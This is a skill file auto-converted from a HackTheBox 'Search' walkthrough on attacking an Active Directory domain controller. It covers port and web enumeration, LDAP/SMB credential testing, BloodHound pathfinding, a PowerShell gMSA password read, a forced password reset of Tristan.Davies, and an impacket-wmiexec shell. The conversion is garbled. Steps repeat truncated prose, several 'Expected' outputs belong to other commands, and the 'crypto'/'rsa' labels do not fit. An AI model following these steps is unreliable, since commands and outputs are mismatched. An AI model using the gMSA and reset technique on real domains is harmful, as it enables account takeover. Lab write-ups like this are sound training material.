---
id: challenge-search-3feb01
name: Search
description: Welcome to my another writeup! In this HackTheBox Search machine, you'll learn: Enumerating Active Directory via LDAP, BloodHound, Kerberoasting, password spraying, cracking digital certificate, abusing ReadGMSAPassword right, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★★★★☆
category: crypto
triggers: [search, rsa, unknown]
tools: [nmap, gobuster, ffuf, curl, python, file, john, smbclient, dig]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-4ca70c0fe6c6
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [crackmapexec, impacket, bloodhound]
---
# Search

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-4ca70c0fe6c6.json` (`TECH-EA9B53C6F64504F5`)
**Source validation:** `imported`

## When to use

- Search
- rsa
- Unknown

## Steps

### 1. Service Enumeration

As usual, scan the machine for open ports via rustscan and nmap! Rustscan: nmap UDP scan: Add the found domain search.htb in nmap's version scan (-sV) and research CNAME (Common Name) in SSL certificate: According to rustscan and nmap result, we have 21 ports are opened: Based on the scanned ports, the box appeared to be an Active Directory's Domain Controller (DC).

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|13:14:57(HKT)]
└> echo "$RHOSTS search.htb research.search.htb" | sudo tee -a /etc/hosts
{target_ip} search.htb research.search.htb
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|13:05:44(HKT)] └> export RHOSTS={target_ip} ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|13:05:50(HKT)] └> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt [...] PORT STATE SERVICE REASON VERSION 53/tcp open domain? syn-ack 80/tcp open http syn-ack Microsoft IIS httpd 10.0 |_http-server-header: Microsoft-IIS/10.0 | http-methods: | Supported Methods: OPTIONS TRACE GET HEAD POS

### 2. DNS on TCP/UDP port 53

Try to get ANY records in domain search.htb: Nothing...

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|13:20:16(HKT)] └> dig -t ANY search.htb [...] ;search.htb. IN ANY [...]

### 3. HTTP on TCP port 80

Home page: It seems like a typical template website. Content discovery via gobuster: main.html: It's just the Colorlib's thank you page. The /staff looks interesting, but it just returns "403 Forbidden" HTTP status code: Maybe we need to be authenticated? The /certsrv is an endpoint that configures an HTTPS binding for the CA (Certification Authority), but it needs the Domain Admins credentials if I recalled correctly.

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|13:17:12(HKT)] └> gobuster dir -u http://search.htb/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 40 [...] /css (Status: 301) [Size: 145] [--> http://search.htb/css/] /images (Status: 301) [Size: 148] [--> http://search.htb/images/] /js (Status: 301) [Size: 144] [--> http://search.htb/js/] /Images (Status: 301) [Size: 148] [--> http://search.htb/Images/] /fonts (Status: 301) [Size: 147] [--> http://search.htb

### 4. LDAP(S) on TCP port 389, 636, 3268, 3269

Try null credentials: Nope.

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|13:38:59(HKT)] └> ldapsearch -x -H ldap://$RHOSTS -D '' -w '' -b "DC=research,DC=search,DC=htb" [...] # search result search: 2 result: 1 Operations error text: 000004DC: LdapErr: DSID-0C090A5C, comment: In order to perform this opera tion a successful bind must be completed on the connection., data 0, v4563 [...]

### 5. HTTPS on TCP port 443

Accept the certificate: The exact same web application in HTTP. Fuzzing subdomain: Nothing...

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|13:45:26(HKT)] └> ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -u https://search.htb/ -H "Host: FUZZ.search.htb" -fw 13260 [...] :: Progress: [114441/114441] :: Job [1/1] :: 401 req/sec :: Duration: [0:06:20] :: Errors: 0 ::

### 6. SMB on TCP port 445

Try to enumerate shares via guess login: Nope. We need credentials.

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|13:27:45(HKT)]
└> smbclient -L //search.htb/ -U "%''"
session setup failed: NT_STATUS_LOGON_FAILURE
```

### 7. Initial Foothold

After enumerated every single thing I could ever think of, I then decided to read the official writeup. Indeed, I missed something. In the web application, the "Our Features" section has an image that contains credentials?? What??? Armed with above information, we can use LDAP or SMB to check the credentials are valid. However, we might be locked out to an account due to the password policy in the Group Policy. So, it's recommended to do it in LDAP. After some guessing, the user Hope Sharp's use

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|15:38:56(HKT)]
└> smbclient -L //search.htb/ -U "hope.sharp"
Password for [WORKGROUP\hope.sharp]:

	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	CertEnroll      Disk      Active Directory Certificate Services share
	helpdesk        Disk
	IPC$            IPC       Remote IPC
	NETLOGON        Disk      Logon server share
	RedirectedFolders$ Disk
	SYSVOL          Disk      Logon server share
```

**Expected:** Send password to Hope Sharp {Redacted} ... ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|15:00:03(HKT)] └> ldapsearch -x -H ldap://$RHOSTS -D 'hopesharp@search.htb' -w '{Redacted}' -b "DC=search,DC=htb" ldap_bind: Invalid credentials (49) additional info: 80090308: LdapErr: DSID-0C090439, comment: AcceptSecurityContext error, data 52e, v4563 ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|15:00:05(HKT)] └> ldapsearch -x -H ldap://$RHOSTS -D 'hope.sharp@search.htb' -w '{Reda

### 8. Initial Foothold (command 2)

After enumerated every single thing I could ever think of, I then decided to read the official writeup. Indeed, I missed something. In the web application, the "Our Features" section has an image that contains credentials?? What??? Armed with above information, we can use LDAP or SMB to check the credentials are valid. However, we might be locked out to an account due to the password policy in the Group Policy. So, it's recommended to do it in LDAP. After some guessing, the user Hope Sharp's use

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|16:00:15(HKT)]
└> sudo neo4j start
Directories in use:
home:         /usr/share/neo4j
config:       /usr/share/neo4j/conf
logs:         /usr/share/neo4j/logs
plugins:      /usr/share/neo4j/plugins
import:       /usr/share/neo4j/import
data:         /usr/share/neo4j/data
certificates: /usr/share/neo4j/certificates
licenses:     /usr/share/neo4j/licenses
run:          /usr/share/neo4j/run
Starting Neo4j.
Started neo4j (pid:237440). It is available at http://localhost:7474
There may be a short delay until the server is ready.
```

**Expected:** Send password to Hope Sharp {Redacted} ... ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|15:00:03(HKT)] └> ldapsearch -x -H ldap://$RHOSTS -D 'hopesharp@search.htb' -w '{Redacted}' -b "DC=search,DC=htb" ldap_bind: Invalid credentials (49) additional info: 80090308: LdapErr: DSID-0C090439, comment: AcceptSecurityContext error, data 52e, v4563 ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|15:00:05(HKT)] └> ldapsearch -x -H ldap://$RHOSTS -D 'hope.sharp@search.htb' -w '{Reda

### 9. Initial Foothold (command 3)

After enumerated every single thing I could ever think of, I then decided to read the official writeup. Indeed, I missed something. In the web application, the "Our Features" section has an image that contains credentials?? What??? Armed with above information, we can use LDAP or SMB to check the credentials are valid. However, we might be locked out to an account due to the password policy in the Group Policy. So, it's recommended to do it in LDAP. After some guessing, the user Hope Sharp's use

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|16:00:38(HKT)]
└> bloodhound
```

**Expected:** Send password to Hope Sharp {Redacted} ... ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|15:00:03(HKT)] └> ldapsearch -x -H ldap://$RHOSTS -D 'hopesharp@search.htb' -w '{Redacted}' -b "DC=search,DC=htb" ldap_bind: Invalid credentials (49) additional info: 80090308: LdapErr: DSID-0C090439, comment: AcceptSecurityContext error, data 52e, v4563 ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|15:00:05(HKT)] └> ldapsearch -x -H ldap://$RHOSTS -D 'hope.sharp@search.htb' -w '{Reda

### 10. Sierra.Frye to Tristan.Davies

Next, we can use BloodHound's "Pathfinding" function to analysis what can we do with this domain user: Hmm... Domain user Sierra.Frye is a member of ITSEC, and it has ReadGMSAPassword privilege to gMSA, and gMSA has GenericAll privilege! When a group has ReadGMSAPassword, its members can read the gMSA (Group Managed Service Accounts) password of the account! According to Microsoft, gMSA is to generate a really strong password (240-byte long) and reset the password every 30 days. Also, according

```bash
# Get BIR-ADFS-GMSA account:
$gmsa = Get-ADServiceAccount -Identity "BIR-ADFS-GMSA" -Properties "msDS-ManagedPassword"

# Parse blob
$passwordBlob = ConvertFrom-ADManagedPasswordBlob -Blob $gmsa.'msDS-ManagedPassword'
$currentPassword = $passwordBlob.CurrentPassword
$secureCurrentPassword = $passwordBlob.SecureCurrentPassword
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|18:25:57(HKT)] └> impacket-wmiexec research.search.htb/Tristan.Davies:'FinallyPwnedThisAD!!GG'@search.htb [...] C:\>whoami search\tristan.davies C:\>ipconfig /all Windows IP Configuration Host Name . . . . . . . . . . . . : Research Primary Dns Suffix . . . . . . . : search.htb Node Type . . . . . . . . . . . . : Hybrid IP Routing Enabled. . . . . . . . : No WINS Proxy Enabled. . . . . . . . : No DNS Suffix Search List. . . . . . : search

### 11. Sierra.Frye to Tristan.Davies (command 2)

Next, we can use BloodHound's "Pathfinding" function to analysis what can we do with this domain user: Hmm... Domain user Sierra.Frye is a member of ITSEC, and it has ReadGMSAPassword privilege to gMSA, and gMSA has GenericAll privilege! When a group has ReadGMSAPassword, its members can read the gMSA (Group Managed Service Accounts) password of the account! According to Microsoft, gMSA is to generate a really strong password (240-byte long) and reset the password every 30 days. Also, according

```bash
$credential = New-Object System.Management.Automation.PSCredential($gmsa.name, $secureCurrentPassword)
Invoke-Command -ComputerName 127.0.0.1 -Credential $credential -ScriptBlock {whoami}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|18:25:57(HKT)] └> impacket-wmiexec research.search.htb/Tristan.Davies:'FinallyPwnedThisAD!!GG'@search.htb [...] C:\>whoami search\tristan.davies C:\>ipconfig /all Windows IP Configuration Host Name . . . . . . . . . . . . : Research Primary Dns Suffix . . . . . . . : search.htb Node Type . . . . . . . . . . . . : Hybrid IP Routing Enabled. . . . . . . . : No WINS Proxy Enabled. . . . . . . . : No DNS Suffix Search List. . . . . . : search

### 12. Sierra.Frye to Tristan.Davies (command 3)

Next, we can use BloodHound's "Pathfinding" function to analysis what can we do with this domain user: Hmm... Domain user Sierra.Frye is a member of ITSEC, and it has ReadGMSAPassword privilege to gMSA, and gMSA has GenericAll privilege! When a group has ReadGMSAPassword, its members can read the gMSA (Group Managed Service Accounts) password of the account! According to Microsoft, gMSA is to generate a really strong password (240-byte long) and reset the password every 30 days. Also, according

```bash
Invoke-Command -ComputerName 127.0.0.1 -ScriptBlock {Set-ADAccountPassword -Identity Tristan.Davies -reset -NewPassword (ConvertTo-SecureString -AsPlainText 'FinallyPwnedThisAD!!GG' -force)} -Credential $credential
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Search)-[2023.07.27|18:25:57(HKT)] └> impacket-wmiexec research.search.htb/Tristan.Davies:'FinallyPwnedThisAD!!GG'@search.htb [...] C:\>whoami search\tristan.davies C:\>ipconfig /all Windows IP Configuration Host Name . . . . . . . . . . . . : Research Primary Dns Suffix . . . . . . . : search.htb Node Type . . . . . . . . . . . . : Hybrid IP Routing Enabled. . . . . . . . : No WINS Proxy Enabled. . . . . . . . : No DNS Suffix Search List. . . . . . : search

## Placeholders to review

`HKT`, `RHOSTS`, `NT_STATUS_LOGON_FAILURE`, `WORKGROUP`, `ADMIN`, `IPC`, `NETLOGON`, `SYSVOL`, `BIR`, `ADFS`, `GMSA`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
